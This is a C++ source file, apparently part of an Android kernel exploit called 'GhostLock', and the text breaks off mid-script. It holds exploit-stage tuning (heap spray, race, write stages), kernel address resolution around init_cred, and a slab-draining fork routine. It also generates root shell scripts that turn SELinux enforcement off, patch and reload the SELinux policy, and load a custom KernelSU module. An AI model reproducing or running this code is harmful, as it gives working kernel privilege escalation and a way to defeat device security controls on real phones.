/*
 * GhostLock — attack primitives, launch/profile selection and timing.
 *
 * Split out of main.cpp so the orchestration entry stays a thin adapter. The
 * statement order and log text are unchanged from the original translation
 * unit.
 */

#include "attack/ops.hpp"
#include "support/fatal_error.hpp"

#include "session/exploit_session.hpp"

#include <algorithm>
#include <array>
#include <string>
#include <string_view>
#include <linux/perf_event.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/utsname.h>

namespace ghostlock::attack {
    void log_execution_settings(const profile::kernel_offsets *profile) {
        if (!profile) return;
        const profile::execution_settings *e = &profile->execution;
        const auto log_exec = [](const char *key, auto value) {
            pr_info("debug.execution.%s=%u\n", key, static_cast<unsigned>(value));
        };
        pr_info("debug.execution.begin release=%s\n", profile->uname_r);
        log_exec("recommended_cpus.main", e->recommended_main_cpu);
        log_exec("recommended_cpus.consumer", e->recommended_consumer_cpu);
        log_exec("selected_cpus.main", config::runtime_config_snapshot().main_cpu);
        log_exec("selected_cpus.consumer", config::runtime_config_snapshot().consumer_cpu);
        log_exec("heap.prepare_max_attempts", e->heap_prepare_max_attempts);
        log_exec("heap.prepare_timeout_ms", e->heap_prepare_timeout_ms);
        log_exec("heap.kernelsnitch_timeout_ms", e->heap_kernelsnitch_timeout_ms);
        log_exec("race.route_wait_ms", e->race_route_wait_ms);
        log_exec("race.setup_settle_us", e->race_setup_settle_us);
        log_exec("race.state_poll_interval_us", e->race_state_poll_interval_us);
        log_exec("stages.w1_attempts", e->w1_attempts);
        log_exec("stages.w1_settle_us", e->w1_settle_us);
        log_exec("stages.w1_scratch_repair_attempts", e->w1_scratch_repair_attempts);
        log_exec("stages.w2_attempts", e->w2_attempts);
        log_exec("stages.w2_settle_us", e->w2_settle_us);
        log_exec("stages.w3_chain_rounds", e->w3_chain_rounds);
        log_exec("stages.w3_attempts", e->w3_attempts);
        log_exec("stages.w3_settle_us", e->w3_settle_us);
        log_exec("routes.tcp_zerocopy.attempts", e->tcp_attempts);
        log_exec("routes.tcp_zerocopy.arm_sequence", e->tcp_arm_sequence);
        log_exec("routes.tcp_zerocopy.post_receive_hold_iterations",
                 e->tcp_post_receive_hold_iterations);
        log_exec("routes.select_stack.enter_delay_us", e->select_enter_delay_us);
        log_exec("routes.select_stack.timeout_us", e->select_timeout_us);
        log_exec("routes.select_stack.consumer_max_calls", e->select_consumer_max_calls);
        log_exec("routes.select_stack.consumer_burst_calls",
                 e->select_consumer_burst_calls);
        log_exec("handoff.pre_dispatch_settle_ms", e->handoff_pre_dispatch_settle_ms);
        log_exec("handoff.module_poll_attempts", e->handoff_module_poll_attempts);
        log_exec("handoff.module_poll_interval_ms", e->handoff_module_poll_interval_ms);
        log_exec("handoff.enforce_poll_attempts", e->handoff_enforce_poll_attempts);
        log_exec("handoff.enforce_poll_interval_ms", e->handoff_enforce_poll_interval_ms);
        pr_info("debug.execution.end\n");
    }

    /* Entries carry a phys load address only when measured; otherwise MTK uses
     * the DRAM base, xring its constant, qcom its GKI version. */
    void resolve_profile_addresses(void) {
        if (session::g_exploit_session.addresses.init(&session::g_exploit_session.profile) != 0)
            throw FatalError{};
        pr_info("soc: %s; kernel_phys_load=0x%llx\n",
                session::g_exploit_session.addresses.soc_name(&session::g_exploit_session.profile),
                (unsigned long long) session::g_exploit_session.addresses.phys_load());
        pr_info("init_cred image=%016zx alias=%016zx\n",
                (size_t) session::g_exploit_session.addresses.init_cred_image_addr(),
                (size_t) session::g_exploit_session.addresses.data_alias(
                    session::g_exploit_session.addresses.init_cred_image_addr()));
    }

    void install_profile(const profile::kernel_offsets &decoded) {
        struct utsname uts;
        if (uname(&uts) < 0) throw FatalError{};
        pr_info("kernel: %s\n", uts.release);
#ifdef TARGET_KERNEL_RELEASE
        if (std::string_view(uts.release) != TARGET_KERNEL_RELEASE) {
            pr_error("build requires kernel %s, got %s\n",
                     TARGET_KERNEL_RELEASE, uts.release);
            throw FatalError{};
        }
#endif
        if (!decoded.uname_r || std::string_view(decoded.uname_r) != uts.release) {
            pr_error("profile release mismatch: expected %s, got %s\n", uts.release,
                     decoded.uname_r ? decoded.uname_r : "<missing>");
            throw FatalError{};
        }
        /* PROFILE-SUGGEST-01: execution tuning arrives fully merged from Kotlin;
         * the native side only consumes the resolved values. */
        session::g_exploit_session.profile = profile::TargetProfile::from(&decoded);
        pr_success("resolved profile loaded: %s\n",
                   session::g_exploit_session.profile.release());
        if (config::runtime_config_snapshot().apply_profile(&session::g_exploit_session.profile) != 0)
            throw FatalError{};
        config::runtime_config_snapshot().log();
        log_execution_settings(session::g_exploit_session.profile.values());
        resolve_profile_addresses();
    }

    /* Lowest start and highest end of the System RAM banks in a /proc/iomem dump.
     * A nested bank lies inside its parent, so it cannot widen either bound. */
    static int32_t iomem_map_span(FILE *f, uint64_t *map_span) {
        unsigned long long base = 0, top = 0;
        char *line = nullptr;
        size_t cap = 0;
        int32_t found = 0;

        while (getline(&line, &cap, f) > 0) {
            size_t len = strlen(line);
            unsigned long long a, b;
            int32_t used = 0;

            while (len && (line[len - 1] == '\n' || line[len - 1] == '\r')) {
                line[--len] = '\0';
            }
            /* %n pins the match to the whole line, since sscanf returns 2 even when
             * a trailing literal mismatches */
            if (sscanf(line, " %llx-%llx : System RAM%n", &a, &b, &used) == 2 &&
                used == static_cast<int32_t>(len)) {
                if (!found || a < base) {
                    base = a;
                    found = 1;
                }
                if (b + 1 > top) top = b + 1;
            }
        }
        /* Kept as the C getline/free pair: the ScopeExit experiment grew
         * run_setup_stage by 5 instructions (CPP17 review, rejected). */
        free(line);

        /* the map starts at the dram base the kernel rounded down to a gib, which
         * is what memstart_addr holds */
        base &= ~((1ULL << 30) - 1);
        if (!found || top <= base) return 0;
        *map_span = top - base;
        return 1;
    }

    /* A rooted run leaves its /proc/iomem in the home dir, the only source for
     * this unit's direct map size. */
    void apply_iomem_cache(void) {
        std::array < char, 320 > path{};
        std::array < char, 192 > stamp{};
        uint64_t span = 0;
        int32_t ok = 0;
        const profile::kernel_offsets *values =
                session::g_exploit_session.profile.values();
        const char *release = values && values->uname_r ? values->uname_r : "";

        snprintf(path.data(), path.size(), "%s/sys_iomem", (config::runtime_config_snapshot().home_dir.c_str()));
        if (FILE *f = fopen(path.data(), "r")) {
            auto close_iomem = ghostlock::support::make_scope_exit(
                [f]() noexcept { fclose(f); });
            /* the first line names the release that wrote the dump */
            if (fgets(stamp.data(), static_cast<int32_t>(stamp.size()), f)) {
                /* strcspn returns an index inside the buffer; the store writes the
                 * terminating NUL at worst on the last byte. */
                stamp[strcspn(stamp.data(), "\r\n")] = '\0'; // NOLINT(clang-analyzer-security.ArrayBound)
                const std::string_view stamp_view(stamp.data());
                ok = stamp_view.starts_with("# ") &&
                     stamp_view.substr(2) == release &&
                     iomem_map_span(f, &span);
            }
        }

        /* the base is rounded down to a gib, so a span under that holds no real
         * bank, and the span has to cover the dram the unit reports. it also
         * stays inside the bound the built-in geometry already uses, so a measured
         * end can only narrow what this build would otherwise trust. an
         * unmeasurable ram rejects the dump */
        long pages = sysconf(_SC_PHYS_PAGES), page_sz = sysconf(_SC_PAGE_SIZE);
        uint64_t dram = (pages > 0 && page_sz > 0)
                            ? static_cast<uint64_t>(pages) * static_cast<uint64_t>(page_sz)
                            : 0;
        if (!ok || !dram || span < (1ULL << 30) || span < dram ||
            span >= kernel::DIRECT_MAP_END - kernel::DIRECT_MAP_BASE) {
            pr_info("iomem cache: no usable dump, keeping the built-in geometry\n");
            return;
        }

        kernel::g_direct_map_end = kernel::DIRECT_MAP_BASE + span;
        pr_info("iomem cache: direct_map_end=%016llx\n",
                (unsigned long long) kernel::g_direct_map_end);
    }

    void slab_drain(void) {
        /* Keep this light in untrusted_app. Aggressive fork storms trip LMK/OOM
         * (exit 137) especially right before heap spray. */
        struct timespec up;
        clock_gettime(CLOCK_BOOTTIME, &up);
        int32_t waves = (up.tv_sec > 60) ? 2 : 1;
        int32_t batch = (up.tv_sec > 60) ? 64 : 32;
        for (int32_t wave = 0; wave < waves; wave++) {
            /* Fixed upper bound (batch <= 64): no heap and no vector exception
             * paths in this pre-attack drain. */
            std::array<support::ChildProcess, 64> drain;
            int32_t n = 0;
            for (int32_t i = 0; i < batch; i++) {
                pid_t pid = fork();
                if (pid == 0) {
                    pause();
                    _exit(0);
                }
                if (pid > 0) {
                    if (n >= static_cast<int32_t>(drain.size())) break;
                    drain[static_cast<size_t>(n++)] = support::ChildProcess(pid);
                } else {
                    break;
                }
            }
            /* kill + reap in the original order, now owned by ChildProcess */
            for (int32_t i = 0; i < n; i++) (void) drain[static_cast<size_t>(i)].terminate_and_wait(SIGKILL);
            sched_yield();
            usleep(20000);
        }
    }

    void write_root_script(void) {
        std::string script(12288, '\0');
        support::UniqueFd sfd(
            open((config::runtime_config_snapshot().root_script_path.c_str()), O_WRONLY | O_CREAT | O_TRUNC, 0755));
        if (!sfd.valid()) {
            pr_warning("open root script failed path=%s errno=%d\n",
                       (config::runtime_config_snapshot().root_script_path.c_str()), errno);
            return;
        }

        int32_t n = snprintf(
            script.data(), script.size(),
            "#!/system/bin/sh\n"
            "HOME_DIR='%s'\n"
            "LOG='%s'\n"
            "SAFE_MODE=%d\n"
            "KSUD='%s'\n"
            "MANAGER='%s'\n"
            "KO_DIR='%s'\n"
            "echo \"[*] root script start uid=$(id -u) euid=$(id -u)\" >\"$LOG\"\n"
            "chmod 644 \"$LOG\" 2>/dev/null\n"
            "echo \"[*] seccomp=$(grep Seccomp /proc/self/status 2>/dev/null | tr '\\n' ' ')\" >>\"$LOG\"\n"
            "if [ ! -x \"$KSUD\" ]; then\n"
            "  KSUD=$(find /data/app -path '*/me.weishu.kernelsu.pr*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
            "fi\n"
            "if [ ! -x \"$KSUD\" ]; then\n"
            "  KSUD=$(find /data/app -path '*/me.weishu.kernelsu-*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
            "fi\n"
            "if [ ! -x \"$KSUD\" ]; then\n"
            "  KSUD=$(find /data/app -path '*/com.sukisu.ultra*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
            "fi\n"
            "if [ ! -x \"$KSUD\" ]; then\n"
            "  KSUD=$(find /data/app -path '*/com.resukisu.resukisu*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
            "fi\n"
            "if [ ! -x \"$KSUD\" ]; then\n"
            "  KSUD=$(find /data/app -path '*/org.bakasu.bakasu-*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
            "fi\n"
            "if [ ! -x \"$KSUD\" ]; then\n"
            "  KSUD=$(find /data/app -path '*/com.kowx712.supermanager*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
            "fi\n"
            "if [ -z \"$KSUD\" ]; then KSUD=/data/local/tmp/ksud; fi\n"
            "if [ ! -x \"$KSUD\" ]; then KSUD=/data/adb/ksu/bin/ksud; fi\n"
            "echo \"[*] ksud=$KSUD manager=$MANAGER\" >>\"$LOG\"\n"
            "echo \"[*] ksud_file=$(ls -l \"$KSUD\" 2>/dev/null)\" >>\"$LOG\"\n"
            "echo \"[*] uname=$(uname -r)\" >>\"$LOG\"\n"
            "if [ \"$(id -u)\" -ne 0 ]; then\n"
            "  echo '[!] temp su unavailable; aborting' >>\"$LOG\"\n"
            "  exit 1\n"
            "fi\n"
            /* the rename is atomic, so a failed read leaves the old dump in place */
            "echo \"# $(uname -r)\" >\"$HOME_DIR/sys_iomem.new\"\n"
            "if cat /proc/iomem >>\"$HOME_DIR/sys_iomem.new\" 2>/dev/null && grep -q 'System RAM' \"$HOME_DIR/sys_iomem.new\"; then\n"
            "  mv \"$HOME_DIR/sys_iomem.new\" \"$HOME_DIR/sys_iomem\"\n"
            "  chmod 644 \"$HOME_DIR/sys_iomem\" 2>/dev/null\n"
            "  echo \"[*] iomem cache: cached $(wc -c <\"$HOME_DIR/sys_iomem\") bytes\" >>\"$LOG\"\n"
            "else\n"
            "  rm -f \"$HOME_DIR/sys_iomem.new\"\n"
            "  echo '[!] iomem cache: /proc/iomem read failed' >>\"$LOG\"\n"
            "fi\n"
            /* debug archive: copy kernel/pstore/iomem evidence into the
             * --dump-kernel-log directory (empty disables the dump). */
            "DEBUG_DIR=\"%s\"\n"
            "DUMP_DONE=0\n"
            "dump_debug() {\n"
            "  [ -n \"$DEBUG_DIR\" ] || return 0\n"
            "  [ \"$DUMP_DONE\" = 1 ] && return 0\n"
            "  DUMP_DONE=1\n"
            /* The root child runs as uid 0 but keeps the app's SELinux label, so
             * /storage/emulated/0 is only writable while permissive. Try the
             * archive directory first, log why it failed, then fall back to the
             * app-private home dir, which the app copies out on its next launch. */
            "  OUT=\"$DEBUG_DIR\"\n"
            "  if ! mkdir -p \"$OUT/pstore\" 2>\"$HOME_DIR/sys_dump.err\"; then\n"
            "    echo \"[!] debug dump: cannot write $OUT: $(cat \"$HOME_DIR/sys_dump.err\" 2>/dev/null)\" >>\"$LOG\"\n"
            "    echo \"[*] debug dump: uid=$(id -u) enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null) dir=$(ls -ld \"$OUT\" 2>&1 | tr '\\n' ' ')\" >>\"$LOG\"\n"
            "    OUT=\"$HOME_DIR/sys-dump\"\n"
            "    if ! mkdir -p \"$OUT/pstore\" 2>/dev/null; then\n"
            "      echo '[!] debug dump: no writable directory' >>\"$LOG\"\n"
            "      rm -f \"$HOME_DIR/sys_dump.err\"\n"
            "      return 0\n"
            "    fi\n"
            "    echo \"[*] debug dump: falling back to $OUT\" >>\"$LOG\"\n"
            "  fi\n"
            "  rm -f \"$HOME_DIR/sys_dump.err\"\n"
            "  {\n"
            "    echo '== uname -a =='\n"
            "    uname -a\n"
            "    echo '== /proc/version =='\n"
            "    cat /proc/version\n"
            "    echo '== /proc/cmdline =='\n"
            "    cat /proc/cmdline\n"
            "    echo '== /proc/modules =='\n"
            "    cat /proc/modules\n"
            "    echo '== selinux =='\n"
            "    getenforce 2>/dev/null\n"
            "  } >\"$OUT/kernel-info.txt\" 2>&1\n"
            "  if ! dmesg >\"$OUT/kernel-dmesg.log\" 2>&1; then\n"
            "    echo '[!] dmesg unavailable' >>\"$OUT/kernel-dmesg.log\"\n"
            "  fi\n"
            "  for f in /sys/fs/pstore/*; do\n"
            "    [ -f \"$f\" ] || continue\n"
            "    cp \"$f\" \"$OUT/pstore/\" 2>/dev/null\n"
            "  done\n"
            "  cp /proc/iomem \"$OUT/iomem.txt\" 2>/dev/null\n"
            "  cp \"$LOG\" \"$OUT/ksu.log\" 2>/dev/null\n"
            "  echo \"[*] debug dump written to $OUT\" >>\"$LOG\"\n"
            "}\n"
            "# W1's 64-bit child pointer makes adjacent booleans non-zero.\n"
            "echo 0 > /sys/fs/selinux/checkreqprot 2>/dev/null\n"
            "if grep -q '^kernelsu[[:space:]]' /proc/modules 2>/dev/null; then\n"
            "  echo '[+] KernelSU already loaded' >>\"$LOG\"\n"
            "fi\n"
            "KVER=$(uname -r | cut -d. -f1-2)\n"
            "AVER=$(uname -r | grep -o 'android[0-9]*' | head -1)\n"
            "if [ -z \"$AVER\" ] || [ -z \"$KVER\" ]; then\n"
            "  echo '[!] cannot parse KMI from uname -r' >>\"$LOG\"\n"
            "  exit 1\n"
            "fi\n"
            "KMI=\"${AVER}-${KVER}\"\n"
            "# safe mode: disable all modules before exec ksud\n"
            "if [ \"$SAFE_MODE\" = \"1\" ]; then\n"
            "  echo \"[*] safe mode: disabling all modules under /data/adb/modules\" >>\"$LOG\"\n"
            "  n=0\n"
            "  for m in /data/adb/modules/*/; do\n"
            "    [ -d \"$m\" ] || continue\n"
            "    if touch \"${m}disable\" 2>/dev/null; then\n"
            "      n=$((n+1))\n"
            "      echo \"  disabled ${m}\" >>\"$LOG\"\n"
            "    fi\n"
            "  done\n"
            "  echo \"[*] safe mode: $n module(s) disabled\" >>\"$LOG\"\n"
            "fi\n"
            "# step 1: restore policy\n"
            "POLICY=$(mktemp \"$HOME_DIR/sys_policy.XXXXXX\") || {\n"
            "  echo '[!] cannot create policy dump' >>\"$LOG\"\n"
            "  exit 1\n"
            "}\n"
            /* Diagnostic: a shell that stops reading its script mid-way reports
             * here with rc=0 (end of script from its point of view), which is how
             * the post-load steps went missing in APP-01 run 20261130-101045. */
            "trap 'MAIN_RC=$?; echo \"[*] main script exit rc=$MAIN_RC\" >>\"$LOG\"; rm -f \"$POLICY\"; dump_debug' EXIT\n"
            "prepare_policy() {\n"
            "  cat /sys/fs/selinux/policy >\"$POLICY\" || return 1\n"
            "  HEADER=$(od -An -tx1 -N24 \"$POLICY\" | tr -d ' \\n')\n"
            "  case \"$HEADER\" in\n"
            "    8cff7cf9080000005345204c696e7578"
            "\?\?\?\?\?\?\?\?\?\?\?\?\?\?\?\?) ;;\n"
            "    *) echo '[!] invalid policy header'; return 1 ;;\n"
            "  esac\n"
            "  # Restore missing Android netlink flags: bits 30/31, byte 23.\n"
            "  CONFIG=$(od -An -tu1 -j23 -N1 \"$POLICY\") || return 1\n"
            "  [ -n \"$CONFIG\" ] || return 1\n"
            "  CONFIG=$(printf '\\\\0%%03o' \"$((CONFIG | 192))\" || return 1)\n"
            "  printf '%%b' \"$CONFIG\" | dd of=\"$POLICY\" bs=1 seek=23 count=1 conv=notrunc\n"
            "}\n"
            "FIXUP_RC=1\n"
            "for i in $(seq 1 10); do\n"
            "  echo \"[*] fixup: attempt $i\" >>\"$LOG\"\n"
            "  if ! prepare_policy >>\"$LOG\" 2>&1; then\n"
            "    sleep 2\n"
            "    continue\n"
            "  fi\n"
            "  BEFORE_POLICYLOAD=$(od -An -tu4 -j12 -N4 /sys/fs/selinux/status 2>/dev/null | tr -d ' ')\n"
            "  load_policy \"$POLICY\" >>\"$LOG\" 2>&1 &\n"
            "  LPID=$!\n"
            "  (sleep 8; kill -9 $LPID 2>/dev/null) &\n"
            "  SPID=$!\n"
            "  wait $LPID 2>/dev/null\n"
            "  FIXUP_RC=$?\n"
            "  kill $SPID 2>/dev/null\n"
            "  if [ \"$FIXUP_RC\" -eq 0 ]; then\n"
            "    AFTER_POLICYLOAD=$(od -An -tu4 -j12 -N4 /sys/fs/selinux/status 2>/dev/null | tr -d ' ')\n"
            "    echo \"[*] policyload before=$BEFORE_POLICYLOAD after=$AFTER_POLICYLOAD\" >>\"$LOG\"\n"
            "    if [ -n \"$AFTER_POLICYLOAD\" ] && [ \"$AFTER_POLICYLOAD\" != \"$BEFORE_POLICYLOAD\" ]; then\n"
            "      break\n"
            "    fi\n"
            "    echo '[!] load_policy returned success without updating SELinux status' >>\"$LOG\"\n"
            "    FIXUP_RC=1\n"
            "  fi\n"
            "  sleep 2\n"
            "done\n"
            "echo \"[*] policy fixup rc=$FIXUP_RC\" >>\"$LOG\"\n"
            "if [ \"$FIXUP_RC\" -eq 0 ]; then\n"
            /* Everything that has to be captured is written *before* the module
             * load: ksud restarts the manager right after late-load returns and
             * takes this shell (same cgroup) with it, so only the writes that
             * happen before that point are guaranteed (see APP-01). */
            "echo \"[*] selinux tail: enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null) label=$(cat /proc/self/attr/current 2>/dev/null) uid=$(id -u)\" >>\"$LOG\"\n"
            "echo \"[*] cgroup=$(cat /proc/self/cgroup 2>/dev/null) ppid=$PPID pid=$$\" >>\"$LOG\"\n"
            "dump_debug\n"
            /* /proc/modules does not list the module on this device (probe line
             * below records both views), so also ask sysfs before paying for a
             * late-load that ends in another manager restart. */
            "MOD_SYSFS=no; [ -d /sys/module/kernelsu ] && MOD_SYSFS=yes\n"
            "MOD_LIST=no; if grep -q kernelsu /proc/modules 2>/dev/null; then MOD_LIST=yes; fi\n"
            "echo \"[*] module probe: sysfs=$MOD_SYSFS modules=$MOD_LIST\" >>\"$LOG\"\n"
            /* Everything that follows the load runs in a detached worker
             * (sys_root_tail.sh) that *waits for the module* instead of
             * continuing this shell: ksud's manager restart takes the app cgroup
             * with it, and this shell was also observed to stop reading its own
             * script right after the load (trap line above). The worker owns the
             * manager identity write, the userspace stages and the probes. */
            "if [ \"$MOD_SYSFS\" = yes ] || [ \"$MOD_LIST\" = yes ]; then\n"
            "  KSU_ALREADY=1\n"
            "else\n"
            "  KSU_ALREADY=0\n"
            "fi\n"
            "export KSU_ALREADY\n"
            "echo \"[*] tail spawn: bytes=$(wc -c <\"$HOME_DIR/sys_root_tail.sh\" 2>/dev/null) already=$KSU_ALREADY\" >>\"$LOG\"\n"
            "setsid /system/bin/sh \"$HOME_DIR/sys_root_tail.sh\" >>\"$LOG\" 2>&1 &\n"
            "echo \"[*] tail worker pid=$!\" >>\"$LOG\"\n"
            "if [ \"$KSU_ALREADY\" = 1 ]; then\n"
            "  echo \"[*] kernelsu already loaded; skipping module load\" >>\"$LOG\"\n"
            "else\n"
            "  if [ -x \"$KSUD\" ]; then\n"
            "    chmod 755 \"$KSUD\" 2>/dev/null\n"
            /* Our own kernelsu.ko (CONFIG_KSU_DEBUG) carries the manager-appid
             * parameter; `ksud late-load` in the worker then only runs the
             * userspace stages because the module is already present. */
            "    KO=\"$KO_DIR/${KMI}_kernelsu.ko\"\n"
            "    if [ -f \"$KO\" ]; then\n"
            /* sys_keep_permissive: module init defers its setenforce(true) to this
             * script (see third_party/kernelsu/ko/README.md); otherwise the
             * "kernel" domain cannot write the app data dir, the sysfs parameter or
             * even exec toybox applets, and the userspace stages never run. */
            "      \"$KSUD\" insmod \"$KO\" allow_shell=0 sys_keep_permissive=1 >>\"$LOG\" 2>&1\n"
            "      echo \"[*] insmod exit=$? ko=$KO\" >>\"$LOG\"\n"
            "    else\n"
            "      echo \"[!] no ko for kmi=$KMI; falling back to the embedded module\" >>\"$LOG\"\n"
            "    fi\n"
            "  else\n"
            "    echo '[!] ksud missing; cannot load the module' >>\"$LOG\"\n"
            "  fi\n"
            "fi\n"
            "echo \"[*] main script done\" >>\"$LOG\"\n"
            "else\n"
            "  echo '[!] fixup failed; SELinux left permissive' >>\"$LOG\"\n"
            "fi\n"
            /* Last line of the script: its presence proves the tail ran to the
             * end, its absence after a verdict line means the shell was killed
             * or frozen before finishing (the log is the only witness left). */
            "echo \"[*] script tail done\" >>\"$LOG\"\n",
            (config::runtime_config_snapshot().home_dir.c_str()),
            (config::runtime_config_snapshot().ksu_log_path.c_str()),
            session::g_exploit_session.profile.safe_mode() ? 1 : 0,
            (config::runtime_config_snapshot().ksud_path.c_str()),
            (config::runtime_config_snapshot().ksu_manager_package.c_str()),
            (config::runtime_config_snapshot().ksu_ko_dir.c_str()),
            (config::runtime_config_snapshot().debug_dir.c_str()));
        if (n < 0 || n >= static_cast<int32_t>(script.size())) {
            pr_warning("root script too long\n");
            return;
        }
        if (write(sfd.get(), script.data(), static_cast<size_t>(n)) != n) {
            pr_warning("write root script failed errno=%d\n", errno);
        }
        sfd.reset();
        chmod((config::runtime_config_snapshot().root_script_path.c_str()), 0755);
        pr_info("root script written path=%s bytes=%d\n", (config::runtime_config_snapshot().root_script_path.c_str()),
                n);
    }

    /* Detached post-load worker (see the "tail spawn" block in the root script).
     * It waits for the module instead of inheriting the load's side effects, so
     * the manager identity and the userspace stages survive the manager restart
     * that ends the first shell. */
    void write_root_tail_script(void) {
        std::string script(8192, '\0');
        std::string tail_path = config::runtime_config_snapshot().home_dir + "/sys_root_tail.sh";
        support::UniqueFd sfd(open(tail_path.c_str(), O_WRONLY | O_CREAT | O_TRUNC, 0755));
        if (!sfd.valid()) {
            pr_warning("open root tail script failed path=%s errno=%d\n", tail_path.c_str(), errno);
            return;
        }

        /* ksud's late-load ends with `am force-stop <package>` + `am start` to give
         * the manager a fresh ksu fd. Our management surface already gets one by
         * running in its own process (`:manager`, created after the load), and the
         * restart cannot come back on this ROM: `am` reports `Can't find service:
         * activity` (rc=20) from this domain, so the force-stop only dropped the UI
         * to the launcher. Naming a placeholder package keeps the app alive. */
        const std::string manager_package = config::runtime_config_snapshot().ksu_manager_package;
        const std::string restart_target = manager_package.empty() ? std::string() : manager_package + ".keepalive";
        int32_t n = snprintf(
            script.data(), script.size(),
            "#!/system/bin/sh\n"
            "HOME_DIR='%s'\n"
            "LOG='%s'\n"
            "KSUD='%s'\n"
            "MANAGER='%s'\n"
            "RESTART_TARGET='%s'\n"
            "DEBUG_DIR='%s'\n"
            "KVER=$(uname -r | cut -d. -f1-2)\n"
            "AVER=$(uname -r | grep -o 'android[0-9]*' | head -1)\n"
            "KMI=\"${AVER}-${KVER}\"\n"
            /* Manager appid = uid %% KSU_PER_USER_RANGE, taken from our own data
             * dir (ksud's debug.rs does the same through /data/data/<pkg>). */
            "APPID=$(stat -c %%u \"$HOME_DIR\" 2>/dev/null)\n"
            "if [ -z \"$APPID\" ] && [ -n \"$MANAGER\" ]; then APPID=$(stat -c %%u \"/data/data/$MANAGER\" 2>/dev/null); fi\n"
            "if [ -n \"$APPID\" ]; then APPID=$((APPID %% 100000)); fi\n"
            "echo \"[*] tail start pid=$$ ppid=$PPID appid=$APPID\" >>\"$LOG\"\n"
            /* Diagnostics for the premature shell exit in APP-01 20261130-101045:
             * record what the first shell's script looked like from here. */
            "echo \"[*] tail: main script $(wc -c <\"$HOME_DIR/sys_root.sh\" 2>/dev/null) bytes\" >>\"$LOG\"\n"
            "i=0\n"
            "while [ \"$i\" -lt 150 ]; do\n"
            "  if [ -d /sys/module/kernelsu ] || grep -q kernelsu /proc/modules 2>/dev/null; then break; fi\n"
            "  sleep 0.2\n"
            "  i=$((i + 1))\n"
            "done\n"
            /* Identity first: the parameter is root-only, and the management
             * surface is useless until the kernel knows this app as manager. */
            /* The module's init ends with setenforce(true) and runs *after* the
             * module becomes visible in /sys/module and /proc/modules, so a single
             * "read enforce, drop if 1" right here raced with it: we dropped, the
             * init re-enforced, and every later write (app data dir, even the
             * parameter, whose access(2) check SELinux gates) failed with EACCES.
             * Dropping and verifying in a short loop covers that window. */
            "PARAM=/sys/module/kernelsu/parameters/ksu_debug_manager_appid\n"
            "set_manager_appid() {\n"
            "  if [ -z \"$APPID\" ]; then echo '[!] manager appid unknown' >>\"$LOG\"; return 1; fi\n"
            "  n=0\n"
            "  while [ \"$n\" -lt 30 ]; do\n"
            "    echo 0 > /sys/fs/selinux/enforce 2>/dev/null\n"
            "    echo \"$APPID\" > \"$PARAM\" 2>/dev/null\n"
            "    NOW=$(cat \"$PARAM\" 2>/dev/null)\n"
            "    if [ \"$NOW\" = \"$APPID\" ]; then break; fi\n"
            "    sleep 0.1\n"
            "    n=$((n + 1))\n"
            "  done\n"
            "  if [ \"$NOW\" = \"$APPID\" ]; then\n"
            "    echo \"[*] manager appid=$APPID now=$NOW tries=$n\" >>\"$LOG\"\n"
            "  else\n"
            "    echo \"[!] manager appid write failed want=$APPID now=$NOW enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null) param=$(ls -l \"$PARAM\" 2>&1)\" >>\"$LOG\"\n"
            "  fi\n"
            "}\n"
            "set_manager_appid\n"
            /* The userspace stages (ksud install, sepolicy, stage scripts) are what
             * makes `su` and the module CLI work, so they are skipped only when a
             * previous run in this boot already completed them (/system/bin/su is
             * the marker ksud install leaves behind). */
            /* The marker is the daemon ksud install leaves behind: KernelSU v3.3.1
             * does not create /system/bin/su (su is a su_compat virtual path), so
             * checking it kept this at 1 forever. Module loaded *and* /data/adb/ksud
             * present means the stages already ran in this boot; a fresh boot has
             * KSU_ALREADY=0, so the stages still run once per boot. */
            "if [ \"$KSU_ALREADY\" = 1 ] && [ -x /data/adb/ksud ]; then WILL_LATE_LOAD=0; else WILL_LATE_LOAD=1; fi\n"
            /* Enforcing restore. The userspace stages run in the daemonized ksud,
             * which moves itself into the root cgroup and outlives both this shell
             * and the manager restart that ends the run, so the flip happens in a
             * detached child that leaves the app cgroup first and waits for that
             * daemon to disappear. Flipping while the stages run breaks them:
             * "kernel" cannot write /data/adb (or the app data dir) once enforcing
             * is on, which is what kept /system/bin/su from ever being installed. */
            "( echo $$ > /sys/fs/cgroup/cgroup.procs 2>/dev/null\n"
            "  n=0\n"
            "  if [ \"$WILL_LATE_LOAD\" = 1 ]; then\n"
            "    while [ \"$n\" -lt 40 ]; do\n"
            "      pgrep -f 'libksud.so late-load' >/dev/null 2>&1 && break\n"
            "      sleep 0.1\n"
            "      n=$((n + 1))\n"
            "    done\n"
            "    n=0\n"
            "    while [ \"$n\" -lt 80 ]; do\n"
            "      pgrep -f 'libksud.so late-load' >/dev/null 2>&1 || break\n"
            "      sleep 0.25\n"
            "      n=$((n + 1))\n"
            "    done\n"
            "  fi\n"
            /* The daemon finishes its stages in well under a second on a stock
             * device (logcat: late-load start 43.119 -> manager restart 43.164),
             * and pgrep can miss a process that short. A fixed grace period is the
             * reliable part; the wait above only stretches it when stages are slow
             * (a module install). */
            "  sleep 2\n"
            /* The daemon restarts the manager app at the end of its stages, and the
             * reboot here is the last writer of the identity: the module's own
             * init/observer passes (track_throne) can invalidate or overwrite it in
             * between, and a "not the manager" UI is the symptom. Writing it once
             * more after the restart, while still permissive, is idempotent. */
            "  set_manager_appid\n"
            "  dmesg 2>/dev/null | grep -iE 'manager|appid' | tail -8 | sed 's/^/[*] kmsg /' >>\"$LOG\"\n"
            "  echo \"[*] enforce restore: stages=$WILL_LATE_LOAD waited=$((n / 4))s ksud=$( [ -f /data/adb/ksud ] && echo yes || echo no)\" >>\"$LOG\"\n"
            "  echo 1 > /sys/fs/selinux/enforce 2>/dev/null\n"
            ") >/dev/null 2>&1 &\n"
            "echo \"[*] enforce restorer pid=$!\" >>\"$LOG\"\n"
            "if [ \"$WILL_LATE_LOAD\" = 0 ]; then\n"
            "  echo \"[*] kernelsu already loaded and installed; skipping late-load\" >>\"$LOG\"\n"
            "elif [ -x \"$KSUD\" ]; then\n"
